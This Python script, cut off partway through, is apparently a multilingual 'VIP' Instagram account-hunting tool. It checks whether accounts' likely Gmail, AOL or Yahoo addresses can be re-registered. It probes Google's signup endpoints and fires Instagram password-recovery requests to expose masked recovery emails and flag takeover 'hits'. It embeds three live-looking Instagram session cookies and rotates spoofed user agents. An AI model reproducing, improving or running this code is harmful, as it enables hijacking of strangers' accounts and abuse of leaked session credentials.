import os,sys,re,json,string,random
from random import randrange,choice
import hashlib,uuid,time
from datetime import datetime
from threading import Thread,Lock
import requests,urllib.parse,webbrowser
from colorama import Fore,Style,init
from concurrent.futures import ThreadPoolExecutor,as_completed
import pickle
from itertools import cycle
import httpx,ssl
from rich.console import Console,Group
from rich.panel import Panel
from rich.prompt import Prompt,IntPrompt
from rich.text import Text
from rich.align import Align
from rich.layout import Layout
from rich.table import Table
from rich.live import Live
init(autoreset=True)
console=Console()
_about_session_index=0
_about_session_lock=Lock()
hit_lock=Lock()
VIP_CONFIG={'vip_date_filter':False,'vip_follower_filter':False,'vip_min_followers':5,'vip_date_min':2015,'vip_date_maks':2020,'vip_about_info':True,'vip_country':False}
CONFIG={'insta_graphql':'https://www.instagram.com/api/graphql','google_url':'https://accounts.google.com','form_type':'application/x-www-form-urlencoded; charset=UTF-8','token_file':'tokens.txt','output_file':'@ig_hits.txt','domain':'@gmail.com','id_ranges':[(17750001,279760000,2012),(279760001,900990000,2013),(900990001,1629010000,2014),(1629010001,2369359761,2015),(2369359762,4239516754,2016),(4239516755,6345108209,2017),(6345108210,10016232395,2018),(10016232396,27238602159,2019),(27238602160,46464475395,2020),(46464475395,50289297647,2021),(50289297647,57464707082,2022),(57464707082,63313426938,2023),(63313426938,70134323896,2024),(70313426938,78313496938,2025)]}
hits=0
bad_insta=0
bad_email=0
good_insta=0
total=0
follower_0_50=0
follower_50_250=0
follower_250_plus=0
min_followers=0
gmail_check_count=0
latest_hit_dict=None
ui_lang=None
ABOUT_SESSION_ID=''
ABOUT_CSRF_TOKEN=''
ABOUT_DS_USER_ID=''
ABOUT_COOKIE_STR=''
HARDCODED_SESSIONS=[{'csrftoken':'eppoA4ue7RsUiukICVmplawtt9CVOrWd','mid':'ai1JQQAAAAGg2fMJwoGRF77sblML','ig_did':'8477EB9C-14BF-4C08-8C45-7B669E5EEED9','sessionid':'25342065488%3AySN7yKhvLWwnRP%3A15%3AAYgvJGN1NE9ACOnUsLHRF8rfWuYrAJUJhxiojOcLVg','ds_user_id':'25342065488'},{'csrftoken':'ToANLli24foY5fN2PEBD62y5bzTOxm05','mid':'ai6cXwAAAAGTxKGjL-W7gFeR5ARj','ig_did':'B68E0857-A9D5-4926-A18E-00158DFC2642','sessionid':'19241253954%3AtjEq5nqEO6GNnW%3A2%3AAYhmDB99Y8ZD5THlxU0HlN3uMIXPYvqtHVxl-juFaw','ds_user_id':'19241253954'},{'csrftoken':'MHzXhNAzLBgoGR5k8bmnHvQ6rpNLRseh','mid':'ai6d1QAAAAGPBNc6j3C7v1RyGBEE','ig_did':'13630520-AF31-46A4-BD20-0CD95C1CD2C7','sessionid':'63124438881%3AU4Ch1jSidUlCws%3A4%3AAYj2zjbRLGnbRbMlJIBJKvo9xewKIoqwr0TsdbkwBg','ds_user_id':'63124438881'}]
LANGUAGES={'1':{'title':'💎  VİP İNSTAGRAM TOOL 💎','token':'► Telegram Bot Token','chat_id':'► Telegram Chat ID','filter_title':'--- VIP Filtre Ayarları ---','min_foll':'► Minimum Takipçi (Filtre yoksa 0)','min_date':'► Minimum Tarih (Örn: 2012)','max_date':'► Maksimum Tarih (Örn: 2014)','sys_status':'CEV İNSTAGRAM TOOL','total_scanned':'TOTAL TARANAN','fol_dash':'FOLLOWERS DASHBOARD','latest_hit':'LATEST HIT'},'2':{'title':'💎 VIP INSTAGRAM TOOL 💎','token':'► Telegram Bot Token','chat_id':'► Telegram Chat ID','filter_title':'--- VIP Filter Settings ---','min_foll':'► Minimum Follower (0 for none)','min_date':'► Minimum Date (e.g. 2012)','max_date':'► Maximum Date (e.g. 2014)','sys_status':'INSTAGRAM TOOL','total_scanned':'TOTAL SCANNED','fol_dash':'FOLLOWERS DASHBOARD','latest_hit':'LATEST HIT'},'3':{'title':'💎  İNSTAGRAM TOOL 💎','token':'► توكن بوت التليجرام','chat_id':'► معرف المحادثة (Chat ID)','filter_title':'---  إعدادات فلاتر VIP ---','min_foll':'► الحد الأدنى للمتابعين (0 بدون فلتر)','min_date':'► التاريخ الأدنى (مثال: 2012)','max_date':'► التاريخ الأقصى (مثال: 2014)','sys_status':' INSTAGRAM TOOL','total_scanned':'إجمالي الفحص','fol_dash':'لوحة المتابعين','latest_hit':'أحدث حساب تم صيده'},'4':{'title':'💎 INSTAGRAM TOOL 💎','token':'► Telegram Bot Token','chat_id':'► Telegram Chat ID','filter_title':'---  VIP Filter Settings ---','min_foll':'► Kam se kam Followers (0 = none)','min_date':'► Min Date (Jaise: 2012)','max_date':'► Max Date (Jaise: 2014)','sys_status':'CEV INSTAGRAM TOOL','total_scanned':'KUL SCAN KIYA GAYA','fol_dash':'FOLLOWERS DASHBOARD','latest_hit':'LATEST HIT'}}
def display_vip_config():console.print('\n[bold purple]--- VIP FEATURES ---[/bold purple]');time.sleep(.3);fol_status='[bold green]ON[/bold green]'if VIP_CONFIG['vip_follower_filter']else'[bold red]OFF[/bold red]';console.print(f"  [cyan]►[/cyan] FOLLOWER FILTER : {fol_status}");time.sleep(.1);date_status='[bold green]ON[/bold green]'if VIP_CONFIG['vip_date_filter']else'[bold red]OFF[/bold red]';console.print(f"  [cyan]►[/cyan] DATE FILTER   : {date_status}");time.sleep(.1);about_status='[bold green]ON[/bold green]'if VIP_CONFIG['vip_about_info']else'[bold red]OFF[/bold red]';console.print(f"  [cyan]►[/cyan] COUNTIRY INFO    : {about_status}");console.print('\n')
def vip_login_screen(lang):
	os.system('cls'if os.name=='nt'else'clear');header=Text(lang['title'],style='bold gold1');console.print(Panel(Align.center(header),border_style='gold1'));display_vip_config();token=Prompt.ask(f"[bold green] {lang['token']} [/bold green]");chat_id=Prompt.ask(f"[bold green] {lang['chat_id']} [/bold green]")
	if VIP_CONFIG['vip_follower_filter']or VIP_CONFIG['vip_date_filter']:
		console.print(f"\n[bold purple]{lang['filter_title']}[/bold purple]")
		if VIP_CONFIG['vip_follower_filter']:VIP_CONFIG['vip_min_followers']=IntPrompt.ask(f"[bold yellow]{lang['min_foll']}[/bold yellow]",default=0)
		if VIP_CONFIG['vip_date_filter']:VIP_CONFIG['vip_date_min']=IntPrompt.ask(f"[bold yellow]{lang['min_date']}[/bold yellow]",default=2012);VIP_CONFIG['vip_date_maks']=IntPrompt.ask(f"[bold yellow]{lang['max_date']}[/bold yellow]",default=2014)
	return token,chat_id
def generate_stats_panel():stat_grid=Table.grid(padding=(0,3));stat_grid.add_column(style='bold white',width=18);stat_grid.add_column(justify='left',style='bold cyan');stat_grid.add_row('HITS',f"[bold gold1][ {hits} ][/bold gold1]");stat_grid.add_row('GOOD MAILS',f"[bold green][ {good_insta} ][/bold green]");stat_grid.add_row('BAD INSTA',f"[bold red][ {bad_insta} ][/bold red]");stat_grid.add_row('BAD MAILS',f"[bold red][ {bad_email} ][/bold red]");fol_grid=Table.grid(padding=(0,3));fol_grid.add_column(style='bold white',width=18);fol_grid.add_column(justify='left',style='bold cyan');fol_grid.add_row('0-50 followers',f"[ {follower_0_50} ]");fol_grid.add_row('50-250 followers',f"[ {follower_50_250} ]");fol_grid.add_row('250+ followers',f"[ {follower_250_plus} ]");content=Group(stat_grid,Text('─────────────────────────────',style='gray37'),Text(ui_lang['fol_dash'],style='bold magenta'),Text('─────────────────────────────',style='gray37'),fol_grid,Text('\nTG >> @aadarshpy',style='bold cyan'));return Panel(content,title=f"[bold cyan]{ui_lang['sys_status']}[/bold cyan]",border_style='cyan')
def generate_hit_panel():
	if not latest_hit_dict:content=f"\n \n"
	else:content=f"[bold white]User      :[/bold white] [cyan]{latest_hit_dict['user']}[/cyan]\n[bold white]Domain    :[/bold white] [bold gold1]{latest_hit_dict['domain']}[/bold gold1]\n[bold white]Followers :[/bold white] [bold green]{latest_hit_dict['followers']}[/bold green]\n[bold white]Recovery  :[/bold white] [bold green]{latest_hit_dict['recovery']}[/bold green]\n[gray62]Tarih     : {latest_hit_dict['year']} | Ülke: {latest_hit_dict['country']}[/gray62]"
	return Panel(content,title=f"[bold red]{ui_lang['latest_hit']}[/bold red]",border_style='bold green')
def ustats():
	layout=Layout();layout.split_column(Layout(name='stats',size=18),Layout(name='hit',size=9));os.system('cls'if os.name=='nt'else'clear');header=Text(ui_lang['title'],style='bold gold1');console.print(Panel(Align.center(header),border_style='gold1'))
	with Live(layout,refresh_per_second=10):
		while True:layout['stats'].update(generate_stats_panel());layout['hit'].update(generate_hit_panel());time.sleep(.001)
def get_country_flag(country_name):
	if not country_name or country_name in['-','Paylaşılmadı','None','']:return''
	flags={'Türkiye':'🇹🇷','Irak':'🇮🇶','Fransa':'🇫🇷','Endonezya':'🇮🇩','Arjantin':'🇦🇷','Almanya':'🇩🇪','Amerika Birleşik Devletleri':'🇺🇸','Birleşik Krallık':'🇬🇧','İngiltere':'🇬🇧','İtalya':'🇮🇹','İspanya':'🇪🇸','Hollanda':'🇳🇱','Belçika':'🇧🇪','İsviçre':'🇨🇭','Avusturya':'🇦🇹','İsveç':'🇸🇪','Norveç':'🇳🇴','Danimarka':'🇩🇰','Finlandiya':'🇫🇮','Polonya':'🇵🇱','Rusya':'🇷🇺','Ukrayna':'🇺🇦','Brezilya':'🇧🇷','Meksika':'🇲🇽','Hindistan':'🇮🇳','Japonya':'🇯🇵','Güney Kore':'🇰🇷','Avustralya':'🇦🇺','Kanada':'🇨🇦','Mısır':'🇪🇬','Suudi Arabistan':'🇸🇦','Birleşik Arap Emirlikleri':'🇦🇪','Katar':'🇶🇦','Kuveyt':'🇰🇼','İran':'🇮🇷','Yunanistan':'🇬🇷','Portekiz':'🇵🇹','Romanya':'🇷🇴','Bulgaristan':'🇧🇬','Macaristan':'🇭🇺','Çekya':'🇨🇿','Hırvatistan':'🇭🇷','Sırbistan':'🇷🇸','Arnavutluk':'🇦🇱','Kosova':'🇽🇰','Malezya':'🇲🇾','Singapur':'🇸🇬','Tayland':'🇹🇭','Vietnam':'🇻🇳','Filipinler':'🇵🇭','Çin':'🇨🇳','Hong Kong':'🇭🇰','Tayvan':'🇹🇼','Gürcistan':'🇬🇪','Azerbaycan':'🇦🇿','Kazakistan':'🇰🇿','Özbekistan':'🇺🇿','Pakistan':'🇵🇰','Bangladeş':'🇧🇩','Kolombiya':'🇨🇴','Şili':'🇨🇱','Peru':'🇵🇪','Venezuela':'🇻🇪','Güney Afrika':'🇿🇦','Nijerya':'🇳🇬','Kenya':'🇰🇪','Fas':'🇲🇦','Tunus':'🇹🇳','Cezayir':'🇩🇿','Libya':'🇱🇾','Sudan':'🇸🇩','Etyopya':'🇪🇹','Gana':'🇬🇭','Tanzanya':'🇹🇿','Uganda':'🇺🇬','Kamerun':'🇨🇲','Fildişi Sahili':'🇨🇮','Senegal':'🇸🇳','Ürdün':'🇯🇴','Lübnan':'🇱🇧','Suriye':'🇸🇾','Yemen':'🇾🇪','Umman':'🇴🇲','Bahreyn':'🇧🇭','İsrail':'🇮🇱','Filistin':'🇵🇸','Afganistan':'🇦🇫','Sri Lanka':'🇱🇰','Nepal':'🇳🇵','Myanmar':'🇲🇲','Kamboçya':'🇰🇭','Moğolistan':'🇲🇳','Kırgızistan':'🇰🇬','Tacikistan':'🇹🇯','Türkmenistan':'🇹🇲','Yeni Zelanda':'🇳🇿','İrlanda':'🇮🇪','Slovakya':'🇸🇰','Slovenya':'🇸🇮','Bosna Hersek':'🇧🇦','Karadağ':'🇲🇪','Kuzey Makedonya':'🇲🇰','Moldova':'🇲🇩','Belarus':'🇧🇾','Litvanya':'🇱🇹','Letonya':'🇱🇻','Estonya':'🇪🇪','Lüksemburg':'🇱🇺','Malta':'🇲🇹','Kıbrıs':'🇨🇾','İzlanda':'🇮🇸','Ermenistan':'🇦🇲','Ekuador':'🇪🇨','Bolivya':'🇧🇴','Paraguay':'🇵🇾','Uruguay':'🇺🇾','Küba':'🇨🇺','Dominik Cumhuriyeti':'🇩🇴','Haiti':'🇭🇹','Porto Riko':'🇵🇷','Guatemala':'🇬🇹','Honduras':'🇭🇳','El Salvador':'🇸🇻','Nikaragua':'🇳🇮','Kosta Rika':'🇨🇷','Panama':'🇵🇦','Trinidad ve Tobago':'🇹🇹','Jamaika':'🇯🇲'}
	if country_name in flags:return flags[country_name]
	country_lower=country_name.lower()
	for key in flags:
		if key.lower()in country_lower or country_lower in key.lower():return flags[key]
	return''
def _build_cookie_str(s):return f"csrftoken={s['csrftoken']}; ig_did={s['ig_did']}; mid={s['mid']}; ds_user_id={s['ds_user_id']}; sessionid={s['sessionid']}"
def _next_about_session():
	global _about_session_index,ABOUT_SESSION_ID,ABOUT_CSRF_TOKEN,ABOUT_DS_USER_ID,ABOUT_COOKIE_STR
	with _about_session_lock:s=HARDCODED_SESSIONS[_about_session_index%len(HARDCODED_SESSIONS)];_about_session_index+=1
	ABOUT_SESSION_ID=s['sessionid'];ABOUT_CSRF_TOKEN=s['csrftoken'];ABOUT_DS_USER_ID=s['ds_user_id'];ABOUT_COOKIE_STR=_build_cookie_str(s);return s
def _random_about_session():s=random.choice(HARDCODED_SESSIONS);cookie_str=_build_cookie_str(s);return s['sessionid'],s['csrftoken'],s['ds_user_id'],cookie_str
ABOUT_WEB_UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36 OPR/128.0.0.0'
about_tokens={'fb_dtsg':None,'lsd':None,'rev':'1035271382','bkv':'61fc9465e13b77eaa110f317859102ba7fb93a0a2bcc08c46473da6713640739'}
about_token_lock=Lock()
def about_refresh_tokens(cookie_str=None,username='instagram'):
	global about_tokens;global ABOUT_SESSION_ID,ABOUT_COOKIE_STR
	if not ABOUT_SESSION_ID:return False
	_cookie=cookie_str or ABOUT_COOKIE_STR
	try:
		resp=requests.get(f"https://www.instagram.com/{username}/",headers={'User-Agent':ABOUT_WEB_UA,'Accept':'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8','Accept-Language':'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7','Accept-Encoding':'gzip, deflate','Cookie':_cookie,'Referer':'https://www.instagram.com/'});html=resp.text;m=re.search('"f":"([^"]+)"',html);m2=re.search('"LSD"[^}]*"token":"([^"]+)"',html);m3=re.search('"server_revision":(\\d+)',html);m4=re.search('__bkv=([a-f0-9]{40,})',html);m5=re.search('"hsi":"([^"]+)"',html);dyn_m=re.search('"__dyn":"([^"]+)"',html);csr_m=re.search('"__csr":"([^"]+)"',html)
		with about_token_lock:
			if m:about_tokens['fb_dtsg']=m.group(1)
			if m2:about_tokens['lsd']=m2.group(1)
			if m3:about_tokens['rev']=m3.group(1)
			if m4:about_tokens['bkv']=m4.group(1)
			if m5:about_tokens['hsi']=m5.group(1)
			if dyn_m:about_tokens['dyn']=dyn_m.group(1)
			if csr_m:about_tokens['csr']=csr_m.group(1)
		return about_tokens['fb_dtsg']is not None
	except Exception as ex:return False
def about_token_refresher():
	while True:
		try:
			if not about_tokens.get('fb_dtsg'):_next_about_session();about_refresh_tokens(ABOUT_COOKIE_STR)
			else:about_refresh_tokens(ABOUT_COOKIE_STR)
		except:pass
		time.sleep(60)
def get_about_account(user_id,username):
	if not about_tokens.get('fb_dtsg'):about_refresh_tokens(ABOUT_COOKIE_STR,username)
	result=_try_get_about(user_id,username)
	if result.get('join_date')or result.get('country')or result.get('former_usernames'):return result
	try:_next_about_session();about_refresh_tokens(ABOUT_COOKIE_STR,username);result2=_try_get_about(user_id,username);return result2
	except:pass
	return result
def _try_get_about(user_id,username):
	try:
		_sid,_csrf,_dsid,_cookie=_random_about_session()
		with about_token_lock:fb_dtsg=about_tokens.get('fb_dtsg');lsd=about_tokens.get('lsd')or''.join(random.choices(string.ascii_letters+string.digits,k=10));rev=about_tokens.get('rev','1035271382');bkv=about_tokens.get('bkv','61fc9465e13b77eaa110f317859102ba7fb93a0a2bcc08c46473da6713640739')
		if not fb_dtsg:return{'join_date':None,'country':None,'former_usernames':[]}
		hsi=about_tokens.get('hsi','7618017801523903853');dyn=about_tokens.get('dyn','7xeUjG1mxu1syUbFp41twpUnwgU7SbzEdF8aUco2qwJxS0DU2wx609vCwjE1EE2Cw8G11wBz81s8hwGxu786a3a1YwBgao6C0Mo2');csr=about_tokens.get('csr','');jazoest='2'+str(sum(ord(c)for c in fb_dtsg));spin_t=str(int(time.time()));post_params={'__d':'www','__user':'0','__a':'1','__req':'15','__hs':'20529.HYP:instagram_web_pkg.2.1...0','dpr':'1','__ccg':'EXCELLENT','__rev':rev,'__hsi':hsi,'__dyn':dyn,'__csr':csr,'__comet_req':'7','__crn':'comet.igweb.PolarisProfilePostsTabRoute','fb_dtsg':fb_dtsg,'jazoest':jazoest,'lsd':lsd,'__spin_r':rev,'__spin_b':'trunk','__spin_t':spin_t,'params':json.dumps({'referer_type':'ProfileMore','target_user_id':str(user_id)})};url=f"https://www.instagram.com/async/wbloks/fetch/?appid=com.bloks.www.ig.about_this_account&type=app&__bkv={bkv}";resp=requests.post(url,headers={'User-Agent':ABOUT_WEB_UA,'Accept':'*/*','Accept-Language':'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7','Accept-Encoding':'gzip, deflate','Content-Type':'application/x-www-form-urlencoded;charset=UTF-8','Origin':'https://www.instagram.com','Referer':f"https://www.instagram.com/{username}/",'Cookie':_cookie,'X-CSRFToken':_csrf,'sec-fetch-dest':'empty','sec-fetch-mode':'cors','sec-fetch-site':'same-origin'},data=urllib.parse.urlencode(post_params));raw=resp.text
		if raw.startswith('for (;;);'):raw=raw[9:]
		parsed=json.loads(raw)
		if parsed.get('error')or parsed.get('status')=='fail':
			with about_token_lock:about_tokens['fb_dtsg']=None
			return{'join_date':None,'country':None,'former_usernames':[]}
		result={'join_date':None,'country':None,'former_usernames':[]};text_str=json.dumps(parsed,ensure_ascii=False)
		for pat in['Katılma tarihi ([A-Za-z\\u00c7\\u00e7\\u011e\\u011f\\u0130\\u0131\\u00d6\\u00f6\\u015e\\u015f\\u00dc\\u00fc]+ \\d{4})','Date joined ([A-Za-z]+ \\d{4})']:
			m=re.search(pat,text_str)
			if m:result['join_date']=m.group(1);break
		try:
			data_arr=parsed.get('payload',{}).get('layout',{}).get('bloks_payload',{}).get('data',[])
			for item in data_arr:
				if isinstance(item,dict):
					d=item.get('data',{});key=d.get('key','')
					if'about_this_account_country'in key and'visibility'not in key:result['country']=d.get('initial','Paylaşılmadı');break
		except:pass
		former=re.findall('nceki kullan[^"]*"([a-zA-Z0-9._]{2,30})"',text_str)
		if former:result['former_usernames']=list(set(former))
		return result
	except Exception:return{'join_date':None,'country':None,'former_usernames':[]}
USER_AGENTS=['Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)','Instagram 319.0.0.30.121 Android (31/12; 440dpi; 1080x2400; xiaomi; M2101K6G; sweet; qcom; en_GB; 454782345)','Instagram 322.0.0.45.112 Android (34/14; 480dpi; 1240x2772; OnePlus; CPH2449; ONEPLUS11; qcom; en_US; 489234551)','Instagram 322.0.0.45.112 Android (34/14; 420dpi; 1080x2400; google; Pixel 7; panther; gs201; en_US; 493245782)','Instagram 318.0.0.22.110 Android (29/10; 400dpi; 1080x2310; HUAWEI; ELE-L29; hwELE; kirin980; en_GB; 439875334)','Instagram 320.0.0.34.109 Android (33/13; 440dpi; 1080x2400; vivo; V2145; PD2145; mt6893; en_US; 478932112)','Instagram 321.0.0.28.120 Android (33/13; 420dpi; 1080x2400; samsung; SM-S911B; dm1q; qcom; en_US; 475223914)','Instagram 321.0.0.28.120 Android (33/13; 440dpi; 1080x2400; xiaomi; 2211133G; ruby; mt6983; en_US; 467882419)','Instagram 319.0.0.30.121 Android (32/12; 480dpi; 1080x2412; OnePlus; CPH2413; NE2213; qcom; en_GB; 453228190)','Instagram 318.0.0.22.110 Android (30/11; 420dpi; 1080x2400; realme; RMX3311; serpent; qcom; en_US; 442119875)','Instagram 320.0.0.34.109 Android (33/13; 440dpi; 1080x2340; samsung; SM-M526BR; m52x; qcom; en_US; 483662991)','Instagram 322.0.0.45.112 Android (34/14; 400dpi; 1080x2400; sony; XQ-CT72; pdx234; qcom; en_US; 498722341)','Instagram 319.0.0.30.121 Android (31/12; 420dpi; 1080x2400; oppo; CPH2457; PHB110; mt6895; en_US; 462775910)','Instagram 321.0.0.28.120 Android (33/13; 480dpi; 1080x2340; samsung; SM-A346B; a34x; mt6877; en_GB; 479201567)','Instagram 322.0.0.45.112 Android (34/14; 440dpi; 1080x2400; motorola; XT2303-2; crosby; qcom; en_US; 492874115)','Instagram 318.0.0.22.110 Android (30/11; 420dpi; 1080x2376; honor; FNE-NX9; fne; kirin9000; en_GB; 431597221)','Instagram 320.0.0.34.109 Android (33/13; 400dpi; 1080x2400; xiaomi; 2201117TY; veux; qcom; en_US; 487266531)','Instagram 319.0.0.30.121 Android (32/12; 440dpi; 1080x2340; samsung; SM-M336B; m33x; exynos1280; en_US; 471823650)','Instagram 321.0.0.28.120 Android (33/13; 420dpi; 1080x2400; realme; RMX3710; halo; mt6833; en_GB; 469862234)','Instagram 322.0.0.45.112 Android (34/14; 480dpi; 1440x3120; lg; LM-V600; judyln; qcom; en_US; 499178234)']
def r(n):return''.join(random.choices(string.ascii_letters+string.digits,k=n))
_CHECK_EMAIL_UA='Instagram 166.0.0.30.120 Android (30/11; 1440dpi; 2560x1440; samsung; SM-G973F; x86_64; tablet; en_US; kirin)'
_CHECK_EMAIL_URL='https://i.instagram.com/api/v1/users/check_email/'
def rest_web_check_email(email):
	try:
		with httpx.Client(http2=True)as client:response=client.post(_CHECK_EMAIL_URL,data={'email':email},headers={'User-Agent':_CHECK_EMAIL_UA,'content-type':'application/x-www-form-urlencoded; charset=UTF-8'});data=response.json();return data.get('allow_shared_email_registration')is True
	except:return False
def get_instagram_profile(username):
	ctx=ssl.create_default_context();ciphers='ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384';ctx.set_ciphers(ciphers);headers={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36','Accept':'*/*','Accept-Language':'en-US,en;q=0.9,tr;q=0.8','Sec-Ch-Ua':'"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"','Sec-Ch-Ua-Mobile':'?0','Sec-Ch-Ua-Platform':'"Windows"','Sec-Fetch-Dest':'empty','Sec-Fetch-Mode':'cors','Sec-Fetch-Site':'same-origin','x-ig-app-id':'936619743392459','x-ig-www-claim':'0','x-requested-with':'XMLHttpRequest','Referer':f"https://www.instagram.com/{username}/"};url=f"https://i.instagram.com/api/v1/users/web_profile_info/?username={username}"
	try:
		with httpx.Client(http2=True,verify=ctx,headers=headers)as client:
			response=client.get(url)
			if response.status_code==200:return response.json()
	except Exception:pass
def rest_bloks(email):
	try:
		headers={'User-Agent':'Instagram 368.0.0.45.96 Android (30/11; 440dpi; 1080x2220; Xiaomi/Redmi; 23127PN0CC; begonia; mt6785; ar_EG; 700073482)','Content-Type':'application/x-www-form-urlencoded','x-bloks-version-id':'dbfb0f84b6481f4ec0a033d7947fb45db546b8cee18dde220c4c1eefd3bb3dcb','x-ig-app-id':'567067343352427'};data={'search_query':email,'bloks_versioning_id':'dbfb0f84b6481f4ec0a033d7947fb45db546b8cee18dde220c4c1eefd3bb3dcb'};r=httpx.Client(http2=True,headers=headers).post('https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/',data=data)
		if f"We sent a link to {email}. Use that link to confirm your account."in r.text:return email
		return
	except Exception:return
_SEND_AJAX_URL='https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/'
def rest_v1(username):
	try:
		payload={'email_or_username':username,'flow':'fxcal'};headers={'User-Agent':'Instagram Android','x-csrftoken':'missing','accept-language':'tr-TR,tr;q=0.9'}
		with httpx.Client(http2=True,headers=headers)as c:r=c.post(_SEND_AJAX_URL,data=payload)
		try:
			data=r.json();response_text=json.dumps(data,ensure_ascii=False)
			if'email bulunamadı'in response_text.lower()or'no user found'in response_text.lower():return'-'
			elif'@'in response_text:
				at_index=response_text.find('@');before_start=response_text.rfind(' ',0,at_index)+1;before_at=response_text[before_start:at_index];after_start=at_index+1;after_end=response_text.find(' ',after_start)
				if after_end==-1:after_end=len(response_text)
				after_at=response_text[after_start:after_end];return f"{before_at}@{after_at}"
			else:return'-'
		except Exception:return r.text.strip()or'-'
	except Exception:return'-'
def cinstagram(username,token,chat_id,user,session):
	global good_insta,bad_insta;gmail_address=f"{username}@gmail.com"
	if rest_web_check_email(gmail_address):good_insta+=1;cgmail(gmail_address,token,chat_id,user,session)
	else:bad_insta+=1
	aol_address=f"{username}@aol.com"
	if rest_web_check_email(aol_address):good_insta+=1;caol(aol_address,token,chat_id,user)
	else:bad_insta+=1
	yahoo_address=f"{username}@yahoo.com"
	if rest_web_check_email(yahoo_address):good_insta+=1;cyahoo(yahoo_address,token,chat_id,user)
	else:bad_insta+=1
def gtokens():
	max_retries=2;endpoint='/signin/v2/usernamerecovery?flowName=GlifWebSignIn&flowEntry=ServiceLogin&hl=en-GB'
	for attempt in range(max_retries+1):
		try:
			ingilizalfabesiamk='abcdefghijklmnopqrstuvwxyz';n1=''.join(choice(ingilizalfabesiamk)for _ in range(randrange(6,9)));n2=''.join(choice(ingilizalfabesiamk)for _ in range(randrange(3,9)));host=''.join(choice(ingilizalfabesiamk)for _ in range(randrange(15,30)));headers={'accept':'*/*','accept-language':'en-GB,en;q=0.9','content-type':'application/x-www-form-urlencoded;charset=UTF-8','google-accounts-xsrf':'1','user-agent':random.choice(USER_AGENTS)};res1=requests.get(f"{CONFIG['google_url']}{endpoint}",headers=headers)
			if res1.status_code!=200:continue
			tok=re.search('data-initial-setup-data="%.@.null,null,null,null,null,null,null,null,null,&quot;(.*?)&quot;,null,null,null,&quot;(.*?)&',res1.text)
			if not tok:continue
			tl=tok.group(2);cookies={'__Host-GAPS':host};headers.update({'authority':'accounts.google.com','origin':CONFIG['google_url'],'referer':f"{CONFIG['google_url']}/signup/v2/createaccount?service=mail&continue=https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F&theme=mn",'user-agent':random.choice(USER_AGENTS)});data={'f.req':f'["{tl}","{n1}","{n2}","{n1}","{n2}",0,0,null,null,"web-glif-signup",0,null,1,[],1]','deviceinfo':'[null,null,null,null,null,"NL",null,null,null,"GlifWebSignIn",null,[],null,null,null,null,2,null,0,1,"",null,null,2,2]'};response=requests.post(f"{CONFIG['google_url']}/_/signup/validatepersonaldetails",cookies=cookies,headers=headers,data=data);tl_new=response.text.split('",null,"')[1].split('"')[0]if'",null,"'in response.text else None
			if tl_new:tl=tl_new
			host=response.cookies.get_dict().get('__Host-GAPS',host)
			with open(CONFIG['token_file'],'w')as f:f.write(f"{tl}//{host}\n")
			return True
		except Exception:continue
	try:
		headers={'accept':'*/*','accept-language':'en','content-type':'application/x-www-form-urlencoded;charset=UTF-8','origin':'https://accounts.google.com','referer':'https://accounts.google.com/','user-agent':random.choice(USER_AGENTS),'x-goog-ext-278367001-jspb':'["GlifWebSignIn"]','x-same-domain':'1'};params={'rpcids':'NHJMOd','source-path':'/lifecycle/steps/signup/username','hl':'en'};email=''.join(choice('abcdefghijklmnopqrstuvwxyz1234567890.')for _ in range(randrange(16,26)));data=f"f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{email}%5C%22%2C0%2C0%2C1%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C17359%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D";response=requests.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute',params=params,headers=headers,data=data);tl_match=re.search('"TL:([^"]+)"',response.text)
		if tl_match:
			tl=tl_match.group(1);host=''.join(choice('abcdefghijklmnopqrstuvwxyz')for _ in range(randrange(15,30)))
			with open(CONFIG['token_file'],'w')as f:f.write(f"{tl}//{host}\n")
			return True
	except Exception:pass
	return False
def save_hit(username,domain,user,token,chat_id):
	global hits,total,good_insta,follower_0_50,follower_50_250,follower_250_plus,latest_hit_dict;reset_text=rest_v1(username);recovery_score='bad recovery'
	if reset_text!='-'and'@'in reset_text:
		reset_domain=reset_text.split('@')[1].lower()
		if reset_domain!=domain.lower():return
		masked_prefix=reset_text.split('@')[0].lower();un_lower=username.lower()
		if'*'in masked_prefix:
			parts=masked_prefix.split('*');start_str=parts[0];end_str=parts[-1];match_start=un_lower.startswith(start_str)if start_str else True;match_end=un_lower.endswith(end_str)if end_str else True
			if match_start and match_end:recovery_score='good recovery'
	with hit_lock:
		user.setdefault('follower_count',0);user.setdefault('following_count',0);user.setdefault('media_count',0);user.setdefault('is_private',False);new_api_data=get_instagram_profile(username)
		if new_api_data and'data'in new_api_data and'user'in new_api_data['data']:
			new_user=new_api_data['data']['user']
			if new_user:
				user['follower_count']=new_user.get('edge_followed_by',{}).get('count',0);user['following_count']=new_user.get('edge_follow',{}).get('count',0);user['media_count']=new_user.get('edge_owner_to_timeline_media',{}).get('count',0);user['is_private']=new_user.get('is_private',False);bio_val=new_user.get('biography')
				if not bio_val and new_user.get('biography_with_entities'):bio_val=new_user['biography_with_entities'].get('raw_text')
				if bio_val is not None:user['biography']=bio_val
				timeline_data=new_user.get('edge_owner_to_timeline_media')
				if timeline_data:user['edge_owner_to_timeline_media']=timeline_data
